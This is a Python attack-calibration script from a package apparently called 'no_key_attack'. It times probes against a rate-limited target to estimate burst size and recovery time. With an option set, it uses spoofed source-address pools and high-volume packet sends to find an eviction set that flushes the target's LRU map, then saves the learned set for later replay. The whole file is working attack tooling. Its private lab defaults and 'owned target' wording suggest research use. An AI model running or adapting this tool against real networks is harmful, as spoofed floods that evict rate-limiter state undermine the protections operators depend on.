#!/usr/bin/env python3
"""Calibrate the admission oracle and optionally discover an eviction batch."""

import argparse
import ipaddress
import json
import math
import sys
import time
from dataclasses import asdict
from pathlib import Path

from no_key_attack.direct import discover
from no_key_attack.network_oracle import (
    NetworkOracle,
    OracleError,
    addresses,
    candidates,
)
from no_key_attack.oracle_profile import (
    TARGET_FIELDS,
    resolve_oracle_settings,
    settings_document,
)

# Flush sources per candidate. Flush and candidate sources spread over the RSS queues alike,
# so a flush twice the evicting batch overfills the target's LRU list as well.
FLUSH_FACTOR = 2
# Admitted probes that time the round trip, each after its own quiet period
ROUND_TRIP_SAMPLES = 3
# A probe counts as dropped after this many of the longest measured round trips
ROUND_TRIP_FACTOR = 2


def choose_window(recovery_ms, probe_timeout_ms, settle_ms, reply_timeout_ms=1):
    """Leave substantial room before the earliest observed natural recovery."""
    shortest = min(recovery_ms)
    deadline = max(1, math.floor(shortest * 0.60))
    timeout = max(reply_timeout_ms, min(probe_timeout_ms, max(1, deadline // 8)))
    if deadline <= 2 * timeout + settle_ms:
        raise OracleError("recovery window is too short for a reliable probe")
    return deadline, timeout


def measure_round_trip(oracle, quiet_ms, max_round_trip_ms):
    """Time the first probe after each quiet period, which the refilled bucket admits."""
    samples = []
    for sample in range(1, ROUND_TRIP_SAMPLES + 1):
        time.sleep(quiet_ms / 1000)
        passed, started = oracle.target_probe(0, sample, max_round_trip_ms)
        if not passed:
            raise OracleError("owned target did not reply within --max-round-trip-ms")
        samples.append(round((time.monotonic_ns() - started) / 1_000_000, 3))
    return samples


def measure_round(oracle, trial_id, max_burst, max_recovery_ms, poll_ms, probe_timeout_ms):
    admitted = 0
    last_admitted = None
    for phase in range(1, max_burst + 2):
        passed, started = oracle.target_probe(trial_id, phase, probe_timeout_ms)
        if not passed:
            break
        admitted += 1
        last_admitted = started
    if admitted == 0:
        raise OracleError("owned target did not reply after the quiet period")
    if admitted > max_burst:
        raise OracleError("no blocking threshold within --max-burst")

    stop = time.monotonic() + max_recovery_ms / 1000
    phase = max_burst + 2
    while time.monotonic() < stop:
        time.sleep(poll_ms / 1000)
        passed, started = oracle.target_probe(trial_id, phase, probe_timeout_ms)
        phase += 1
        if passed:
            return {
                "burst_packets": admitted,
                "recovery_ms": round((started - last_admitted) / 1_000_000, 3),
                "last_admitted_ns": last_admitted,
                "next_admitted_ns": started,
            }
    raise OracleError("no recovery observed before --max-recovery-ms")


def parser():
    cli = argparse.ArgumentParser(description=__doc__)
    cli.add_argument("--interface", default="ens19")
    cli.add_argument("--source", default="10.77.0.2")
    cli.add_argument("--destination", default="10.77.0.1")
    cli.add_argument("--source-port", type=int, default=50000)
    cli.add_argument("--destination-port", type=int, default=1234)
    cli.add_argument("--chaff-port", type=int, default=1235)
    cli.add_argument("--flush-network", default="10.192.0.0/11")
    cli.add_argument("--flush-keys", type=int)
    cli.add_argument("--chaff-packets-per-key", type=int, default=2)
    cli.add_argument("--max-online-packets", type=int, default=4_000_000)
    cli.add_argument("--quiet-ms", type=int, default=2000)
    cli.add_argument("--rounds", type=int, default=4)
    cli.add_argument("--max-burst", type=int, default=64)
    cli.add_argument("--max-recovery-ms", type=int, default=5000)
    cli.add_argument("--max-quiet-ms", type=int, default=30000)
    cli.add_argument("--poll-ms", type=int, default=5)
    cli.add_argument("--probe-timeout-ms", type=int, default=10)
    cli.add_argument("--max-round-trip-ms", type=int, default=3000)
    cli.add_argument("--settle-ms", type=int, default=5)
    cli.add_argument("--pace-us", type=int, default=0)
    cli.add_argument("--probe-eviction", action="store_true")
    cli.add_argument("--candidate-network", default="10.100.0.0/16")
    cli.add_argument("--candidate-seed", type=int, default=707)
    cli.add_argument("--initial-keys", type=int, default=64)
    cli.add_argument("--max-keys", type=int, default=2048)
    cli.add_argument("--repeats", type=int, default=3)
    cli.add_argument("--required", type=int, default=2)
    cli.add_argument("--confirm-repeats", type=int, default=5)
    cli.add_argument("--validation-cycles", type=int, default=5)
    cli.add_argument("--set-output", type=Path)
    cli.add_argument("--output", type=Path, required=True)
    return cli


def validate_arguments(args):
    args.flush_factor = None
    if args.flush_keys is None and args.probe_eviction:
        args.flush_factor = FLUSH_FACTOR
        args.flush_keys = FLUSH_FACTOR * args.initial_keys
    elif args.flush_keys is None:
        args.flush_keys = 512

    positive = (
        "quiet_ms",
        "rounds",
        "max_burst",
        "max_recovery_ms",
        "max_quiet_ms",
        "poll_ms",
        "probe_timeout_ms",
        "max_round_trip_ms",
        "flush_keys",
        "chaff_packets_per_key",
        "max_online_packets",
        "initial_keys",
        "max_keys",
        "repeats",
        "required",
        "confirm_repeats",
        "validation_cycles",
    )
    if any(getattr(args, name) < 1 for name in positive):
        raise ValueError("counts and time bounds must be positive")

    if args.rounds < 2:
        raise ValueError("calibration requires at least two rounds")
    if args.quiet_ms > args.max_quiet_ms:
        raise ValueError("quiet period exceeds its configured maximum")
    if args.initial_keys > args.max_keys:
        raise ValueError("initial key count exceeds its configured maximum")
    if args.required > args.repeats:
        raise ValueError("required admissions exceed the repeat count")
    if args.set_output and not args.probe_eviction:
        raise ValueError("--set-output requires --probe-eviction")


def validate_source_pools(args, settings):
    if not args.probe_eviction:
        return

    candidate_network = addresses(args.candidate_network)
    flush_network = addresses(settings.flush_network)
    if candidate_network.overlaps(flush_network):
        raise ValueError("candidate and flush networks must not overlap")

    endpoints = (ipaddress.ip_address(settings.source), ipaddress.ip_address(settings.destination))
    if any(
        address in network
        for address in endpoints
        for network in (candidate_network, flush_network)
    ):
        raise ValueError("attacker and victim must be outside the spoofed source networks")
    if args.max_keys > candidate_network.num_addresses - 2:
        raise ValueError("candidate network is too small for --max-keys")
    if args.flush_factor and FLUSH_FACTOR * args.max_keys > flush_network.num_addresses - 2:
        raise ValueError("flush network is too small for --max-keys")


def empty_result(settings, args):
    return {
        "schema_version": 1,
        "kind": "attacker_oracle_profile",
        "status": "running",
        "error": None,
        "target": {field: getattr(settings, field) for field in TARGET_FIELDS},
        "calibration": {
            "rounds": [],
            "quiet_ms_initial": args.quiet_ms,
            "max_burst": args.max_burst,
            "probe_timeout_ms": args.probe_timeout_ms,
            "poll_ms": args.poll_ms,
        },
        "operational": {},
        "unknown": ["map_size", "map_mode", "key_mode", "rss_key", "rss_queue"],
    }


def discover_eviction(oracle, settings, args, result):
    started = oracle.sent_packets
    discovery = {
        "status": "running",
        "error": None,
        "initial_keys": args.initial_keys,
        "max_keys": args.max_keys,
        "candidate_network": args.candidate_network,
        "candidate_seed": args.candidate_seed,
        "working_keys": 0,
        "replay_admissions": [],
        "validation_attempts": [],
    }
    result["eviction_discovery"] = discovery
    try:
        pool = candidates(
            args.candidate_network, args.max_keys, args.candidate_seed, settings.chaff_port
        )

        def replayable(flows):
            replay = oracle.cycle(flows, args.validation_cycles, "calibration-replay")
            discovery["working_keys"] = len(flows)
            discovery["replay_admissions"] = replay
            discovery["validation_attempts"].append(
                {
                    "keys": len(flows),
                    "admissions": replay,
                }
            )
            return len(replay) == args.validation_cycles and all(replay)

        learned = discover(
            oracle,
            pool,
            args.initial_keys,
            args.max_keys,
            args.repeats,
            args.required,
            args.confirm_repeats,
            replayable,
            args.flush_factor,
        )
        replay = discovery["replay_admissions"]
        discovery["status"] = "complete"
        result["operational"]["flush_keys"] = settings.flush_keys

        if args.set_output:
            configuration = settings_document(settings)
            configuration["candidate_network"] = args.candidate_network
            configuration["candidate_seed"] = args.candidate_seed
            document = {
                "schema_version": 1,
                "mode": "learn",
                "status": "complete",
                "set_confirmed": True,
                "configuration": configuration,
                "learned_set": [asdict(flow) for flow in learned],
                "replay_admissions": replay,
                "total_packets_sent": oracle.sent_packets - started,
                "source_profile": str(args.output),
            }

            with args.set_output.open("x", encoding="utf-8") as target:
                json.dump(document, target, indent=2)
                target.write("\n")
            discovery["set_file"] = str(args.set_output)
    except (OSError, ValueError, OracleError) as error:
        discovery["status"] = "inconclusive"
        discovery["error"] = str(error)
    discovery["packets_sent"] = oracle.sent_packets - started


def main(argv=None):
    cli = parser()
    args = cli.parse_args(argv)

    try:
        validate_arguments(args)
        settings = resolve_oracle_settings(args)
        validate_source_pools(args, settings)
    except (OSError, ValueError, KeyError) as error:
        cli.error(str(error))

    result = empty_result(settings, args)
    oracle = None
    burst = None
    recovery = []
    deadline = None

    try:
        oracle = NetworkOracle(settings)

        # The path's round trip decides when a missing reply means a drop
        round_trips = measure_round_trip(oracle, args.quiet_ms, args.max_round_trip_ms)
        reply_timeout = math.ceil(ROUND_TRIP_FACTOR * max(round_trips))
        probe_timeout = max(args.probe_timeout_ms, reply_timeout)
        result["calibration"]["round_trip_ms"] = round_trips
        result["calibration"]["reply_timeout_ms"] = reply_timeout
        settings.anchor_timeout_ms = max(50, probe_timeout)
        settings.timeout_ms = probe_timeout

        quiet_ms = args.quiet_ms
        for number in range(args.rounds):
            time.sleep(quiet_ms / 1000)
            row = measure_round(
                oracle,
                number + 1,
                args.max_burst,
                args.max_recovery_ms,
                args.poll_ms,
                probe_timeout,
            )
            row["quiet_ms"] = quiet_ms
            result["calibration"]["rounds"].append(row)
            quiet_ms = math.ceil(
                max(args.quiet_ms, (row["burst_packets"] + 2) * row["recovery_ms"])
            )
            if quiet_ms > args.max_quiet_ms:
                raise OracleError("full refill needs a longer quiet period")
            rounds = result["calibration"]["rounds"]
            if number >= 1 and row["burst_packets"] == rounds[-2]["burst_packets"]:
                break

        rounds = result["calibration"]["rounds"]
        if rounds[-1]["burst_packets"] != rounds[-2]["burst_packets"]:
            raise OracleError("burst estimate did not stabilize")
        burst = rounds[-1]["burst_packets"]
        recovery = [row["recovery_ms"] for row in rounds[-2:]]
        if min(recovery) <= 0 or max(recovery) > 1.5 * min(recovery):
            raise OracleError("recovery measurements were inconsistent")
        deadline, timeout = choose_window(
            recovery, probe_timeout, settings.settle_ms, reply_timeout
        )
        settings.burst_packets = burst
        settings.timeout_ms = timeout
        settings.deadline_ms = deadline

        time.sleep(quiet_ms / 1000)
        started, phase = oracle.target_blocked(len(rounds) + 1, 1)
        elapsed_ms = (time.monotonic_ns() - started) / 1_000_000
        if elapsed_ms >= deadline:
            raise OracleError("burst probes consumed the recovery window")
        time.sleep((deadline - elapsed_ms) / 1000)
        control, _ = oracle.target_probe(len(rounds) + 1, phase, timeout)
        result["calibration"]["no_chaff_blocked_at_deadline"] = not control
        if control:
            raise OracleError("no-chaff control recovered before the deadline")

        settings.recovery_wait_ms = math.ceil(max(quiet_ms, 1.5 * max(recovery)))
        result["operational"] = {
            key: value
            for key, value in settings_document(settings).items()
            if key not in TARGET_FIELDS
        }

        result["calibration"]["recovery_ms_range"] = recovery
        result["calibration"]["estimated_rate_pps"] = round(1000 / min(recovery), 3)
        result["status"] = "complete"
        result["calibration"]["packets_sent"] = oracle.sent_packets
        if args.probe_eviction:
            discover_eviction(oracle, settings, args, result)
    except (OSError, ValueError, OracleError, KeyboardInterrupt) as error:
        result["status"] = "inconclusive"
        result["error"] = str(error) or type(error).__name__
    finally:
        if oracle is not None:
            result["calibration"].setdefault("packets_sent", oracle.sent_packets)
            result["total_packets_sent"] = oracle.sent_packets
            oracle.close()

        saved = False
        try:
            with args.output.open("x", encoding="utf-8") as target:
                json.dump(result, target, indent=2)
                target.write("\n")
            saved = True
        except OSError as error:
            print(f"could not save {args.output}: {error}", file=sys.stderr)

    if not saved:
        return 1
    if result["status"] != "complete":
        print(f"calibration inconclusive: {result['error']}", file=sys.stderr)
        return 1
    print(
        f"burst={burst}, recovery~{min(recovery):.1f} ms, "
        f"safe deadline={deadline} ms; saved {args.output}"
    )
    if args.probe_eviction:
        discovery = result["eviction_discovery"]
        print(
            f"eviction search: {discovery['status']}, "
            f"working_keys={discovery['working_keys']}, "
            f"packets={discovery['packets_sent']}"
        )
        if discovery["status"] != "complete":
            return 1
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
